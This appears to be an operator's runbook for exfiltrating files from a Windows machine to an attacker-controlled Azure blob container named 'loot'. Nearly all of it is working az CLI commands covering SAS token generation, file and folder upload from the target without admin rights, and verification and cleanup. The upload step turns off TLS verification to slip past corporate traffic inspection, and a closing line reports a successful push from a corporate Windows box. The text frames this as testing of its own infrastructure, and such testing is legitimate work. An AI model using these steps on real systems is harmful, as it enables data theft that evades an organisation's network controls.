# Azure Blob exfil

Target infra (ours): subscription "Azure subscription 1", RG Exfil_Testing,
storage account exfiltesting02 (Standard LRS, West US), container `loot`.

## 1. One-time setup (VPS)
    az login --use-device-code
    az storage container create -n loot --account-name exfiltesting02

## 2. Generate SAS (never paste a live token into notes — regenerate each time)
    az storage container generate-sas -n loot --account-name exfiltesting02 \
      --permissions racdlw \
      --start $(date -u -d '-10 min' +%Y-%m-%dT%H:%MZ) \
      --expiry $(date -u -d '+7 days' +%Y-%m-%dT%H:%MZ) -o tsv

Note: start in the PAST — fresh SAS + AuthenticationExpired = clock skew, not bad token.

## 3. Push from target (Windows, cmd.exe, no admin, no login)
    set AZURE_CLI_DISABLE_CONNECTION_VERIFICATION=1
    az storage blob upload -c loot --account-name exfiltesting02 \
      --sas-token "PASTE_SAS" -f C:\path\file.txt -n file.txt

SAS MUST be double-quoted: the & inside is a cmd separator.
Corporate TLS inspection -> the DISABLE_CONNECTION_VERIFICATION line.
Big/directory payload:
    az storage copy -s C:\path\folder -d "https://exfiltesting02.blob.core.windows.net/loot?sas=PASTE_SAS"

## 4. Verify (any of these)
    rem VPS — list + download + hash
    az storage blob list -c loot --account-name exfiltesting02 -o table
    az storage blob download -c loot -n file.txt -f /tmp/check --account-name exfiltesting02
    sha256sum /tmp/check
    rem browser — SAS is also a read URL:
    https://exfiltesting02.blob.core.windows.net/loot/file.txt?PASTE_SAS
    rem target — must match the VPS hash
    certutil -hashfile C:\path\file.txt SHA256

## 5. Cleanup
    az storage account keys renew -g Exfil_Testing -n exfiltesting02 --key primary  # kills all SAS now
    az group delete -n Exfil_Testing --yes                                           # or nuke the RG

Result 2026-12-02: cpfsexfil.txt (1895 B) pushed from corporate Windows box via az+SAS.
sha256 f042aeab63b8995a86923b2b60214a41d6ec57770e4e0e86fe3077142def98c1 — byte-perfect.
